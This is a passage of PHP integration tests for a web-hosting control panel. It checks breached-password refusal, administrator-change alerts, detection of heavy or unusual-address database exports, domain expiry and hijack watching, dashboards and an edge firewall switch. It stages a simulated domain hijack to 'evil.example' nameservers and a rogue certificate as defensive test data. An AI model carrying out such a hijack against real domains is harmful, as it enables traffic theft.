        assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM account_notices WHERE user_id = ? AND kind = 'sign_in_country'", [$cust]));

        // The worker sends each person's notices as one email, to them only.
        $notices = new \ManageHost\Security\AccountNotices($db);
        $db->query("UPDATE account_notices SET status = 'sent' WHERE user_id NOT IN (?, ?) AND status = 'queued'", [$admin, $cust]);
        $sent = $notices->send(null, $mail->transport());
        assert_same(3, $sent);
        $byTo = [];
        foreach ($mail->sent as $m) {
            $byTo[$m['body']['to'][0]] = $m['body'];
        }
        assert_same(['watch-admin@wildye.test', 'jo@watch.test'], array_keys($byTo));
        assert_same('2 notices about your WILDYE account', $byTo['watch-admin@wildye.test']['subject']);
        assert_true(str_starts_with($byTo['jo@watch.test']['subject'], 'Sign-in from a new country'));
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM account_notices WHERE status = 'queued' AND user_id IN (?, ?)", [$admin, $cust]));
        // GhostParse down: they wait (and are dropped after 3 days, not sent late).
        $notices->queue($cust, 'password', 'Your password was changed', 'x');
        $mail->fail = [503, '{"error":"unavailable","message":"try later"}'];
        assert_same(0, $notices->send(null, $mail->transport()));
        assert_same('queued', $db->scalar("SELECT status FROM account_notices WHERE user_id = ? AND kind = 'password'", [$cust]));
        $mail->fail = null;
        assert_same(0, $notices->send(time() + 4 * 86400, $mail->transport()));
        assert_same('skipped', $db->scalar("SELECT status FROM account_notices WHERE user_id = ? AND kind = 'password'", [$cust]));
        assert_same(null, $notices->holder($quiet), 'a customer without a login has nobody to email');
        assert_same($cust, (int) $notices->holder($cust)['id']);

        // Signed in as the admin from now on.
        $_SESSION = [];
        $_SERVER['REMOTE_ADDR'] = '81.2.69.20';
        \ManageHost\Core\Auth::login($user, false);
        \ManageHost\Core\Session::put('_sign_in_ip', '81.2.69.20');
        \ManageHost\Security\BreachedPasswords::$fake = function (string $prefix): ?string {
            $sha = strtoupper(sha1('Password12345!'));
            return $prefix === substr($sha, 0, 5) ? substr($sha, 5) . ':120' : '';
        };
        $users = new \ManageHost\Controllers\UserController();
        $post = fn (array $p) => new \ManageHost\Core\Request('POST', '/users', [], $p, ['REMOTE_ADDR' => '81.2.69.20']);

        // Their Account page lists the browsers and the emails sent.
        $page = (new \ManageHost\Controllers\AccountController())->show(new \ManageHost\Core\Request('GET', '/account'))->body;
        assert_true(str_contains($page, 'Where you&#039;ve signed in') || str_contains($page, "Where you've signed in"));
        assert_true(str_contains($page, 'Chrome on Windows') && str_contains($page, 'Safari on iPhone'));
        assert_true(str_contains($page, '2 notices') || str_contains($page, 'Sign-in from a new country'), 'recent emails listed');

        // A breached password is refused when set; a new administrator alerts the team.
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $users->store($post(['name' => 'New Admin', 'email' => 'new-admin@wildye.test', 'role' => 'admin', 'password' => 'Password12345!'])));
        $users->store($post(['name' => 'New Admin', 'email' => 'new-admin@wildye.test', 'role' => 'admin', 'password' => 'a different long passphrase']));
        $newAdmin = (int) $db->scalar("SELECT id FROM users WHERE email = 'new-admin@wildye.test'");
        $ev = $db->first("SELECT * FROM security_events WHERE kind = 'account_change' ORDER BY id DESC");
        assert_true($ev !== null && $ev['severity'] === 'critical' && str_contains($ev['summary'], 'New administrator new-admin@wildye.test added by watch-admin@wildye.test'));
        // Resetting another admin's second factor and email: critical, and both addresses are told.
        $req = $post(['name' => 'New Admin', 'email' => 'renamed-admin@wildye.test', 'role' => 'admin', 'is_active' => '1', 'reset_2fa' => '1']);
        $req->params = ['id' => (string) $newAdmin];
        $users->update($req);
        assert_true((bool) $db->scalar("SELECT 1 FROM security_events WHERE kind = 'account_change' AND summary LIKE 'Two-factor authentication was removed from administrator renamed-admin@wildye.test%'"));
        $told = $db->all("SELECT kind, email, body FROM account_notices WHERE user_id = ? ORDER BY id", [$newAdmin]);
        assert_same(['account', 'account_old_email'], array_column($told, 'kind'));
        assert_same('new-admin@wildye.test', $told[1]['email'], 'the old address hears too');
        assert_true(str_contains($told[0]['body'], 'authenticator app and passkeys were removed') && str_contains($told[0]['body'], 'Watch Admin (WILDYE team)'));
        // Making a customer an administrator is critical too.
        $req = $post(['name' => 'No Login', 'email' => 'nologin@watch.test', 'role' => 'admin', 'is_active' => '1', 'password' => 'yet another long passphrase']);
        $req->params = ['id' => (string) $quiet];
        $users->update($req);
        assert_true((bool) $db->scalar("SELECT 1 FROM security_events WHERE kind = 'account_change' AND summary = 'nologin@watch.test was made an administrator by watch-admin@wildye.test'"));

        // At sign-in a breached password is flagged (weekly), and cleared once it's no longer found.
        $row = $db->first('SELECT * FROM users WHERE id = ?', [$cust]);
        \ManageHost\Security\BreachedPasswords::checkAtSignIn($db, $row, 'Password12345!');
        assert_true($db->scalar('SELECT password_breached_at FROM users WHERE id = ?', [$cust]) !== null);
        \ManageHost\Security\BreachedPasswords::checkAtSignIn($db, $db->first('SELECT * FROM users WHERE id = ?', [$cust]), 'something else entirely');
        assert_true($db->scalar('SELECT password_breached_at FROM users WHERE id = ?', [$cust]) !== null, 'not checked again within the week');
        $db->update('users', ['password_checked_at' => gmdate('Y-m-d H:i:s', time() - 8 * 86400)], 'id = ?', [$cust]);
        \ManageHost\Security\BreachedPasswords::checkAtSignIn($db, $db->first('SELECT * FROM users WHERE id = ?', [$cust]), 'something else entirely');
        assert_same(null, $db->scalar('SELECT password_breached_at FROM users WHERE id = ?', [$cust]));

        // Exports: the customer is told about each one and each download; a person taking many is a security event.
        $database = ['id' => 0, 'name' => 'watch_shop', 'user_id' => $cust];
        $export = ['scope' => 'table', 'table_name' => 'orders', 'filename' => 'watch_shop-orders.csv'];
        \ManageHost\Security\AccountWatch::exported($database, $export, false);
        $n = $db->first("SELECT * FROM account_notices WHERE user_id = ? AND kind = 'export'", [$cust]);
        assert_true($n !== null && str_contains($n['body'], 'the table orders') && str_contains($n['body'], 'Watch Admin (WILDYE team)'));
        for ($i = 0; $i < 3; $i++) {
            \ManageHost\Core\Auth::audit('database.export_download', 'watch_shop: watch_shop-orders.csv');
            \ManageHost\Security\AccountWatch::exported($database, $export, true);
        }
        assert_same(3, (int) $db->scalar("SELECT COUNT(*) FROM account_notices WHERE user_id = ? AND kind = 'export_download'", [$cust]));
        $ev = $db->first("SELECT * FROM security_events WHERE kind = 'export_volume' ORDER BY id DESC");
        assert_true($ev !== null && str_contains($ev['summary'], 'watch-admin@wildye.test has downloaded 3 database exports in a day'));
        assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM security_events WHERE kind = 'export_volume'"), 'once a day per person, not per download');
        assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM security_events WHERE kind = 'unusual_address'"), 'from the address they signed in from');
        // The same session from an address this person never signed in from.
        $_SERVER['REMOTE_ADDR'] = '203.0.113.66';
        \ManageHost\Security\AccountWatch::exported($database, $export, true);
        $ev = $db->first("SELECT * FROM security_events WHERE kind = 'unusual_address'");
        assert_true($ev !== null && str_contains($ev['summary'], 'from 203.0.113.66'));
        // An admin's own database has no customer to tell.
        $before = (int) $db->scalar('SELECT COUNT(*) FROM account_notices');
        \ManageHost\Security\AccountWatch::exported(['id' => 0, 'name' => 'internal', 'user_id' => null], $export, false);
        assert_same($before, (int) $db->scalar('SELECT COUNT(*) FROM account_notices'));
    } finally {
        \ManageHost\Security\SignIns::$setCookie = null;
        \ManageHost\Security\BreachedPasswords::$fake = null;
        $_SESSION = [];
        $_SERVER['REMOTE_ADDR'] = '127.0.0.1';
        \ManageHost\Core\Auth::forget();
        $db->query("DELETE FROM security_events WHERE kind IN ('admin_sign_in', 'account_change', 'export_volume', 'unusual_address')");
        $db->query("DELETE FROM users WHERE email IN ('watch-admin@wildye.test', 'jo@watch.test', 'nologin@watch.test', 'new-admin@wildye.test', 'renamed-admin@wildye.test')");
        Config::set($saved);
    }
});

test('integration: servers report failed services and what is running out; domains are watched for expiry, moves and certificates issued elsewhere', function () {
    $db = Itest::$db;
    $saved = Config::all();
    $now = time();
    $zoneId = null;
    $cust = null;
    try {
        // A real heartbeat reads MySQL's connections and the kernel's file handles, and keeps them on the server.
        $hb = new \ManageHost\Provisioning\Heartbeat($db, new \ManageHost\Provisioning\MysqlAdmin(fn () => \ManageHost\Core\Database::connect('', 0, null, 'root', '', '/run/mysqld/mysqld.sock')->pdo(), new AptTestSystem()), 1, false);
        $hb->beat($now);
        $res = json_decode((string) $db->scalar('SELECT resources FROM servers WHERE id = 1'), true);
        assert_true(is_array($res) && $res['at'] === gmdate('Y-m-d H:i:s', $now), 'saved with the heartbeat');
        assert_true(($res['mysql']['max'] ?? 0) > 0 && ($res['mysql']['connected'] ?? 0) >= 1, 'MySQL connections read');
        assert_true(isset($res['files']['max']) && $res['files']['max'] > 0, 'file handles read');
        assert_same([], $res['failed'], 'no systemd here: nothing failed');

        // What the alerts make of a bad reading.
        $res['failed'] = ['managehost-dbagent.service'];
        $res['mysql']['refused'] = 3;
        $res['oom_at'] = gmdate('Y-m-d H:i:s', $now - 120);
        $res['oom_detail'] = 'php-fpm8.4 (pid 9)';
        $res['oom_count'] = 1;
        $db->update('servers', ['resources' => json_encode($res), 'status' => 'active', 'last_seen_at' => gmdate('Y-m-d H:i:s', $now)], 'id = 1');
        $keys = array_column((new \ManageHost\Alerts\Alerts($db))->conditions($now), 'severity', 'key');
        assert_same('critical', $keys['server.failed:1'] ?? null);
        assert_same('critical', $keys['server.mysql:1'] ?? null);
        assert_same('warning', $keys['server.oom:' . $res['oom_at'] . ':1'] ?? null);
        // A reading older than 10 minutes says nothing (the server-offline alert covers silence).
        $res['at'] = gmdate('Y-m-d H:i:s', $now - 1200);
        $db->update('servers', ['resources' => json_encode($res)], 'id = 1');
        assert_true(!isset(array_column((new \ManageHost\Alerts\Alerts($db))->conditions($now), 'key', 'key')['server.failed:1']));
        $db->update('servers', ['resources' => null], 'id = 1');

        // Domains: a zone and a site whose DNS is elsewhere.
        $cust = $db->insert('users', ['name' => 'Dom Owner', 'email' => 'dom@watch.test', 'password_hash' => 'x', 'role' => 'customer', 'portal_access' => 1, 'created_at' => gmdate('Y-m-d H:i:s')]);
        $zoneId = $db->insert('zones', ['user_id' => $cust, 'name' => 'domwatch.test', 'cf_zone_id' => 'cf-domwatch', 'status' => 'pending', 'name_servers' => json_encode(['bob.ns.cloudflare.com', 'uma.ns.cloudflare.com']), 'created_at' => gmdate('Y-m-d H:i:s')]);
        $otherZone = $db->insert('zones', ['user_id' => $cust, 'name' => 'domwatch-other.test', 'cf_zone_id' => 'cf-domwatch-other', 'status' => 'active', 'name_servers' => json_encode([]), 'created_at' => gmdate('Y-m-d H:i:s')]);
        $rdap = [
            'domwatch.test' => ['expires' => gmdate('Y-m-d\TH:i:s\Z', $now + 20 * 86400), 'ns' => ['uma.ns.cloudflare.com', 'bob.ns.cloudflare.com'], 'registrar' => 'Good Registrar Ltd'],
        ];
        $ct = [];
        $asked = [];
        \ManageHost\Security\DomainWatch::$fake = function (string $url) use (&$rdap, &$ct, &$asked): array {
            $asked[] = $url;
            if (preg_match('#^https://rdap\.org/domain/(.+)$#', $url, $m)) {
                $d = $rdap[rawurldecode($m[1])] ?? null;
                return $d === null ? [404, ''] : [200, json_encode([
                    'events' => [['eventAction' => 'expiration', 'eventDate' => $d['expires']]],
                    'nameservers' => array_map(fn ($n) => ['ldhName' => $n], $d['ns']),
                    'status' => $d['status'] ?? ['active'],
                    'entities' => [['roles' => ['registrar'], 'vcardArray' => ['vcard', [['fn', [], 'text', $d['registrar']]]]]],
                ])];
            }
            if (str_starts_with($url, 'https://api.certspotter.com/')) {
                parse_str((string) parse_url($url, PHP_URL_QUERY), $q);
                if (($q['domain'] ?? '') !== 'domwatch.test') {
                    return [200, '[]']; // other tests' zones: nothing issued
                }
                $after = $q['after'] ?? null;
                return [200, json_encode(array_values(array_filter($ct, fn ($c) => $after === null || (int) $c['id'] > (int) $after)))];
            }
            return [0, ''];
        };
        $watch = new \ManageHost\Security\DomainWatch($db);
        $watch->sync();
        assert_same($cust, (int) $db->scalar("SELECT user_id FROM domain_watch WHERE domain = 'domwatch.test'"));
        assert_same(1, $watch->checkRegistrations($now, 500) >= 1 ? 1 : 0);
        $w = $db->first("SELECT * FROM domain_watch WHERE domain = 'domwatch.test'");
        assert_same(['bob.ns.cloudflare.com', 'uma.ns.cloudflare.com'], json_decode($w['nameservers'], true));
        assert_same(1, (int) $w['ns_matched'], 'pointing at Cloudflare');
        assert_same('Good Registrar Ltd', $w['registrar']);
        // 20 days to go: a warning, and the customer is emailed once.
        $p = array_column($watch->problems($now), null, 'key');
        assert_same('warning', $p['domain.expiry:domwatch.test']['severity'] ?? null);
        assert_true(str_contains($p['domain.expiry:domwatch.test']['subject'], 'expires in 19 days') || str_contains($p['domain.expiry:domwatch.test']['subject'], 'expires in 20 days'));
        $n = $db->first("SELECT * FROM account_notices WHERE user_id = ? AND kind = 'domain_expiry'", [$cust]);
        assert_true($n !== null && str_contains($n['body'], 'Good Registrar Ltd'));
        assert_same(30, (int) $db->scalar("SELECT notified_days FROM domain_watch WHERE domain = 'domwatch.test'"));

        // A day later: moved to another registrar with other nameservers.
        $rdap['domwatch.test'] = ['expires' => gmdate('Y-m-d\TH:i:s\Z', $now + 365 * 86400), 'ns' => ['ns1.evil.example', 'ns2.evil.example'], 'registrar' => 'Other Registrar Inc'];
        $watch->checkRegistrations($now + 86401, 500);
        $ev = $db->all("SELECT * FROM security_events WHERE kind = 'domain_change' ORDER BY id");
        assert_same(2, count($ev));
        assert_true(str_contains($ev[0]['summary'], 'moved to another registrar: Other Registrar Inc') && $ev[0]['severity'] === 'critical');
        assert_true(str_contains($ev[1]['summary'], "domwatch.test's nameservers changed") && $ev[1]['severity'] === 'critical');
        $p = array_column($watch->problems($now + 86401), null, 'key');
        assert_same('critical', $p['domain.ns:domwatch.test']['severity'] ?? null, 'still not on Cloudflare');
        assert_true(!isset($p['domain.expiry:domwatch.test']), 'renewed');
        assert_same(null, $db->scalar("SELECT notified_days FROM domain_watch WHERE domain = 'domwatch.test'"), 'renewal resets the reminders');
        $alertKeys = array_column((new \ManageHost\Alerts\Alerts($db))->conditions($now + 86401), 'key');
        assert_true(in_array('domain.ns:domwatch.test', $alertKeys, true), 'raised as an alert');

        // Certificates: the first look only learns where the log is up to.
        $ct = [
            ['id' => '100', 'dns_names' => ['domwatch.test', '*.domwatch.test'], 'issuer' => ['friendly_name' => 'Google Trust Services WE1'], 'not_before' => '2026-11-01T00:00:00Z', 'not_after' => '2027-01-30T00:00:00Z'],
            ['id' => '101', 'dns_names' => ['old.domwatch.test'], 'issuer' => ['friendly_name' => 'ZeroSSL'], 'not_before' => '2025-01-01T00:00:00Z', 'not_after' => '2025-04-01T00:00:00Z'],
        ];
        assert_same(0, $watch->checkCertificates($now, 50));
        assert_same('101', $db->scalar("SELECT ct_after FROM domain_watch WHERE domain = 'domwatch.test'"));
        // Six hours on: Cloudflare renewed (expected), and someone got a Let's Encrypt certificate for one name.
        $ct[] = ['id' => '102', 'dns_names' => ['*.domwatch.test', 'domwatch.test'], 'issuer' => ['friendly_name' => 'Let\'s Encrypt E6'], 'not_before' => '2026-12-20T00:00:00Z', 'not_after' => '2027-03-20T00:00:00Z'];
        $ct[] = ['id' => '103', 'dns_names' => ['login.domwatch.test'], 'issuer' => ['friendly_name' => 'Let\'s Encrypt R11'], 'not_before' => '2026-12-20T00:00:00Z', 'not_after' => '2027-03-20T00:00:00Z'];
        assert_same(0, $watch->checkCertificates($now + 3600, 50), 'not again within six hours');
        assert_same(1, $watch->checkCertificates($now + 6 * 3600 + 1, 50));
        $ev = $db->first("SELECT * FROM security_events WHERE kind = 'certificate_issued'");
        assert_true(str_contains($ev['summary'], 'login.domwatch.test was issued outside Cloudflare (by Let\'s Encrypt R11)') && $ev['severity'] === 'warning');
        assert_same('103', $db->scalar("SELECT ct_after FROM domain_watch WHERE domain = 'domwatch.test'"));

        // A deleted zone stops being watched.
        $db->query('DELETE FROM zones WHERE id IN (?, ?)', [$zoneId, $otherZone]);
        $zoneId = null;
        $watch->sync();
        assert_same(false, (bool) $db->scalar("SELECT 1 FROM domain_watch WHERE domain = 'domwatch.test'"));
    } finally {
        \ManageHost\Security\DomainWatch::$fake = null;
        $db->query("DELETE FROM security_events WHERE kind IN ('domain_change', 'certificate_issued')");
        $db->query("DELETE FROM domain_watch WHERE domain LIKE 'domwatch%'");
        $db->query("DELETE FROM zones WHERE name LIKE 'domwatch%.test'");
        if ($cust !== null) {
            $db->query('DELETE FROM users WHERE id = ?', [$cust]);
        }
        $db->update('servers', ['resources' => null], 'id = 1');
        Config::set($saved);
    }
});

test('integration: the NOC reads every part from MySQL, and taking an alert stops its reminders', function () {
    $db = Itest::$db;
    $now = time();
    $at = gmdate('Y-m-d H:i:s', $now - 1200);
    $alert = $db->insert('alerts', ['alert_key' => 'noc-test', 'kind' => 'test', 'severity' => 'critical', 'subject' => 'NOC test alert', 'url' => '/servers', 'status' => 'open', 'opened_at' => $at,
        'last_notified_at' => gmdate('Y-m-d H:i:s', $now - 86400), 'notify_count' => 1]);
    $saved = $_SESSION ?? [];
    try {
        $s = (new \ManageHost\Reports\Noc($db))->snapshot($now);
        // The agents' traffic lands in this minute's row; the NOC reads it back.
        $minute = gmdate('Y-m-d H:i:00', $now);
        $db->query('INSERT INTO server_metrics (server_id, minute, load1) VALUES (1, ?, 0.1) ON DUPLICATE KEY UPDATE load1 = load1', [$minute]);
        \ManageHost\Provisioning\Health::network();
        usleep(1_100_000);
        \ManageHost\Provisioning\Health::recordNetwork($db, 1, $now);
        assert_true($db->scalar('SELECT rx_bps FROM server_metrics WHERE server_id = 1 AND minute = ?', [$minute]) !== null, 'the heartbeat records traffic');
        $db->query('UPDATE server_metrics SET rx_bps = 123456789, tx_bps = 98765432 WHERE server_id = 1 AND minute = ?', [$minute]);
        $s = (new \ManageHost\Reports\Noc($db))->snapshot($now);
        $control = array_values(array_filter($s['network']['servers'], fn ($n) => $n['id'] === 1));
        assert_same(123456789, $control[0]['in'] ?? null);
        assert_same(98765432, $control[0]['out'] ?? null);
        foreach (['incidents', 'matrix', 'edges', 'email', 'network', 'timeline'] as $part) {
            assert_true($s[$part] !== null, "{$part} reads on MySQL");
        }
        $mine = array_values(array_filter($s['incidents']['list'], fn ($i) => $i['id'] === $alert));
        assert_same('late', $mine[0]['clock'] ?? null, '20 minutes on a critical alert');
        assert_true($s['matrix'] !== [] && isset($s['matrix'][0]['cells']['reach']), 'a row per server');
        assert_true(in_array('Alert: NOC test alert', array_column($s['timeline'], 'text'), true));
        assert_same('critical', $s['status']['level']);

        $_SESSION = [];
        \ManageHost\Core\Auth::login(Itest::$admin, false);
        $hud = new \ManageHost\Controllers\HudController();
        $page = $hud->noc(new \ManageHost\Core\Request('GET', '/hud/noc'));
        assert_true(str_contains($page->body, 'data-noc') && str_contains($page->body, 'NOC test alert') && str_contains($page->body, '/assets/noc.js'), 'the NOC page carries its snapshot and script');
        assert_true(!str_contains($page->body, '/assets/hud.js'), 'not the overview script');
        $take = new \ManageHost\Core\Request('POST', "/hud/noc/alerts/{$alert}/take", [], ['note' => 'looking at control']);
        $take->params = ['id' => (string) $alert];
        assert_same(200, $hud->take($take)->status);
        $row = $db->first('SELECT acked_by, ack_note FROM alerts WHERE id = ?', [$alert]);
        assert_same((int) Itest::$admin['id'], (int) $row['acked_by']);
        assert_same('looking at control', $row['ack_note']);
        $taken = array_values(array_filter((new \ManageHost\Reports\Noc($db))->snapshot($now)['incidents']['list'], fn ($i) => $i['id'] === $alert));
        assert_same('taken', $taken[0]['clock']);
        assert_true(str_contains((string) $db->scalar("SELECT details FROM audit_log WHERE action = 'alert.take' ORDER BY id DESC LIMIT 1"), 'NOC test alert'));
        // Reminders (every alerts.repeat_hours) skip it while it is taken.
        $due = $db->all("SELECT id FROM alerts WHERE status = 'open' AND one_shot = 0 AND acked_at IS NULL AND last_notified_at IS NOT NULL AND last_notified_at < ?", [gmdate('Y-m-d H:i:s', $now - 3600)]);
        assert_true(!in_array($alert, array_map('intval', array_column($due, 'id')), true));
        $back = new \ManageHost\Core\Request('POST', "/hud/noc/alerts/{$alert}/release");
        $back->params = ['id' => (string) $alert];
        $hud->release($back);
        assert_same(null, $db->scalar('SELECT acked_at FROM alerts WHERE id = ?', [$alert]));
        $gone = new \ManageHost\Core\Request('POST', '/hud/noc/alerts/999999999/take');
        $gone->params = ['id' => '999999999'];
        assert_same(404, $hud->take($gone)->status);
    } finally {
        $_SESSION = $saved;
        $db->query('DELETE FROM alerts WHERE id = ?', [$alert]);
    }
});

test('integration: the heads-up display reads every part from MySQL', function () {
    $db = Itest::$db;
    $now = time();
    $at = gmdate('Y-m-d H:i:s', $now);
    $customer = $db->insert('users', ['name' => 'HUD Customer', 'email' => 'hud-customer@wildye.test', 'password_hash' => 'x', 'role' => 'customer', 'created_at' => $at]);
    $zone = $db->insert('zones', ['name' => 'hud-attack.test', 'cf_zone_id' => 'cf-hud-attack', 'user_id' => $customer, 'status' => 'active', 'created_at' => $at,
        'attack_mode_since' => gmdate('Y-m-d H:i:s', $now - 300), 'attack_mode_reason' => 'Requests 12x normal']);
    $alert = $db->insert('alerts', ['alert_key' => 'hud-test', 'kind' => 'test', 'severity' => 'critical', 'subject' => 'HUD test alert', 'url' => '/servers', 'status' => 'open', 'opened_at' => $at]);
    try {
        $s = (new \ManageHost\Reports\Hud($db))->snapshot($now);
        foreach (['alerts', 'attack', 'servers', 'traffic', 'clusters', 'backups', 'work', 'security', 'platform', 'business'] as $part) {
            assert_true($s[$part] !== null, "{$part} reads on MySQL");
        }
        assert_true($s['alerts']['critical'] >= 1 && in_array('HUD test alert', array_column($s['alerts']['list'], 'subject'), true));
        $mine = array_values(array_filter($s['attack'], fn ($z) => $z['zone'] === 'hud-attack.test'));
        assert_same('Requests 12x normal', $mine[0]['reason'] ?? null);
        assert_true($mine[0]['for'] >= 300 && $mine[0]['for'] < 330);
        assert_same('critical', $s['status']['level']);
        assert_true(count($s['traffic']['requests']) >= 58 && count($s['traffic']['requests']) <= 60, 'a point a minute for the last hour');
        assert_true($s['servers'] !== [] && isset($s['servers'][0]['state'], $s['servers'][0]['cpu']));

        // The page carries the first snapshot; the feed is never cached. (Admin-only routing: HudTest.)
        $saved = $_SESSION ?? [];
        $_SESSION = [];
        \ManageHost\Core\Auth::login(Itest::$admin, false);
        $hud = new \ManageHost\Controllers\HudController();
        $page = $hud->show(new \ManageHost\Core\Request('GET', '/hud'));
        assert_true(str_contains($page->body, 'data-hud') && str_contains($page->body, 'HUD test alert'), 'the first snapshot is in the page');
        assert_true(!str_contains($page->body, 'class="sidebar"'), 'its own screen, without the panel around it');
        $feed = $hud->data(new \ManageHost\Core\Request('GET', '/hud/data'));
        assert_same('no-store', $feed->headers['Cache-Control'] ?? null);
        assert_same('critical', json_decode($feed->body, true)['status']['level'] ?? null);
        $_SESSION = $saved;
    } finally {
        $db->query('DELETE FROM alerts WHERE id = ?', [$alert]);
        $db->query('DELETE FROM zones WHERE id = ?', [$zone]);
        $db->query('DELETE FROM users WHERE id = ?', [$customer]);
    }
});

test('integration: a site moves to the WILDYE firewall, then back to Cloudflare (direct can\'t be chosen), with DNS changed last and the old way in closed after', function () {
    $db = Itest::$db;
    $saved = \ManageHost\Core\Config::all();
    // Let's Encrypt's test server (Pebble) when it is running: MH_TEST_PEBBLE_CA=its minica.pem.
    $pebbleCa = (string) getenv('MH_TEST_PEBBLE_CA');
    $pebble = $pebbleCa !== '' && is_file($pebbleCa);
    \ManageHost\Core\Config::set(array_replace_recursive($saved, ['edge_firewall' => [
        'acme_email' => 'ops@example.test', 'acme_directory' => 'https://localhost:14000/dir', 'acme_ca_file' => $pebbleCa, 'acme_dns_wait' => 0, 'ttl' => 120,
    ], 'paths' => ['acme_key' => '/srv/mh-test/keys/acme-account.key']]));
    $switch = new \ManageHost\Edge\EdgeSwitch($db, Itest::$queue, new TestSystem());
    $drain = function () use ($db): void {
        for ($i = 0; $i < 30 && $db->scalar("SELECT 1 FROM jobs WHERE status = 'queued' AND (server_id IS NULL OR server_id = 1) LIMIT 1"); $i++) {
            $db->query("UPDATE jobs SET run_after = NULL WHERE status = 'queued'");
            $job = Itest::work();
            assert_true($job['status'] !== 'failed', "{$job['type']} failed:\n{$job['log']}");
        }
    };
    $records = function (int $zoneId): array {
        $tag = (string) Itest::$db->scalar('SELECT cf_zone_id FROM zones WHERE id = ?', [$zoneId]);
        $out = [];
        foreach (Itest::$cf->records[$tag] ?? [] as $r) {
            if ($r['name'] === 'edge-shop.test' && in_array($r['type'], ['A', 'AAAA'], true)) {
                $out[] = "{$r['type']} {$r['content']} " . (!empty($r['proxied']) ? 'proxied' : 'dns-only ttl=' . $r['ttl']);
            }
        }
        sort($out);
        return $out;
    };
    $ip = trim((string) shell_exec("hostname -I 2>/dev/null | awk '{print \$1}'"));
    $get = function (array $headers = []) use ($ip): int {
        exec('(pgrep -x nginx >/dev/null && nginx -s reload || nginx) 2>&1');
        usleep(500000);
        $ch = curl_init('https://edge-shop.test/');
        curl_setopt_array($ch, [CURLOPT_RESOLVE => ["edge-shop.test:443:{$ip}"], CURLOPT_SSL_VERIFYPEER => false, CURLOPT_SSL_VERIFYHOST => 0, CURLOPT_RETURNTRANSFER => true, CURLOPT_HTTPHEADER => $headers, CURLOPT_PROXY => '', CURLOPT_NOPROXY => '*', CURLOPT_TIMEOUT => 10]);
        curl_exec($ch);
        return (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
    };
    try {
        $db->query("UPDATE servers SET public_ipv4 = COALESCE(public_ipv4, '192.0.2.10'), public_ipv6 = COALESCE(public_ipv6, '2001:db8::10') WHERE id = 1");
        $id = Itest::sites()->create(Itest::$alice, 'edge-shop.test', Itest::$php, true, (int) Itest::$alice['id']);
        $drain();
        $db->update('sites', ['dns_state' => 'live'], 'id = ?', [$id]);
        $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
        assert_same('cloudflare', $site['edge']);
        assert_same(['A 192.0.2.10 proxied', 'AAAA 2001:db8::10 proxied'], $records((int) $site['zone_id']));

        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $switch->request($site, 'wildye', null), 'no edge server in service yet');
        [$node, $key] = (new \ManageHost\Edge\EdgeNodes($db))->add('edge-lon-1', '203.0.113.10');
        $db->update('edge_nodes', ['status' => 'active'], 'id = ?', [$node['id']]);
        $switch->edgesChanged(null);
        $drain();
        assert_same('0600', substr(sprintf('%o', fileperms(\ManageHost\Edge\EdgeTrust::keyConf())), -4), 'the key file is root-only');
        $realip = (string) file_get_contents(\ManageHost\Edge\EdgeTrust::realipConf());
        assert_true(str_contains($realip, 'set_real_ip_from 203.0.113.10;') && str_contains($realip, 'set_real_ip_from 173.245.48.0/20;'), 'Cloudflare\'s ranges are kept, the edge is added');

        // To the WILDYE firewall.
        if (!$pebble) {
            $db->update('sites', ['cert_issuer' => 'letsencrypt'], 'id = ?', [$id]);
            echo "    (Pebble not set up: MH_TEST_PEBBLE_CA; the certificate step is skipped)\n";
        }
        $switch->request($db->first('SELECT * FROM sites WHERE id = ?', [$id]), 'wildye', (int) Itest::$admin['id']);
        assert_true(\ManageHost\Edge\EdgeTrust::needsOpen($db) === false);
        // The edge loads the site and reports it (the switch waits for that before DNS).
        for ($i = 0; $i < 30 && $db->scalar("SELECT 1 FROM jobs WHERE status = 'queued' AND (server_id IS NULL OR server_id = 1) LIMIT 1"); $i++) {
            $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
            if ($site['edge'] === 'cloudflare' && $records((int) $site['zone_id']) !== ['A 192.0.2.10 proxied', 'AAAA 2001:db8::10 proxied']) {
                throw new TestFailure('DNS changed before the switch reached its last step');
            }
            $cfg = (new \ManageHost\Edge\EdgeConfig($db))->build($db->first('SELECT * FROM edge_nodes WHERE id = ?', [$node['id']]));
            $loaded = in_array($id, array_column($cfg['sites'], 'id'), true) ? [['id' => $id]] : [];
            (new \ManageHost\Edge\EdgeReports($db))->receive($node, ['version' => '0.1.0', 'sites' => $loaded]);
            $db->query("UPDATE jobs SET run_after = NULL WHERE status = 'queued'");
            $job = Itest::work();
            assert_true($job['status'] !== 'failed', "{$job['type']} failed:\n{$job['log']}");
        }
        $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
        assert_same(['wildye', null], [$site['edge'], $site['edge_target']], (string) $site['edge_message']);
        assert_same('letsencrypt', $site['cert_issuer']);
        assert_same(['A 203.0.113.10 dns-only ttl=120'], $records((int) $site['zone_id']), 'visitors go to the edge, not to the server');
        $vhost = (string) file_get_contents(\ManageHost\Provisioning\Paths::nginxSite((string) $site['domain']));
        assert_true(str_contains($vhost, 'if ($mh_edge_ok = 0) { return 403; }'), 'settled: only the edge gets in');
        assert_true(!str_contains($vhost, 'ssl_verify_client on'), 'Cloudflare\'s client certificate isn\'t asked for');
        if ($pebble) {
            $pem = (string) file_get_contents(\ManageHost\Provisioning\Paths::certificate((string) $site['domain']));
            assert_true(str_contains((string) openssl_x509_parse($pem)['issuer']['CN'], 'Pebble'), 'the servers have a Let\'s Encrypt (Pebble) certificate');
        }
        if ($ip !== '') {
            assert_same(403, $get(), 'going round the edge is refused');
            // Past nginx's check (502: this test doesn't start the site's PHP pool).
            $code = $get(['X-WFW-Key: ' . (new \ManageHost\Edge\EdgeNodes($db))->settings()['origin_key']]);
            assert_true($code > 0 && $code !== 403, "the edge (with its key) gets in: {$code}");
            assert_same(403, $get(['X-WFW-Key: ' . str_repeat('0', 64)]), 'a wrong key is refused');
        }

        // Direct (no proxy) is retired: the servers' addresses stay hidden.
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $switch->request($site, 'direct', null), 'direct can\'t be chosen');

        // And back to Cloudflare.
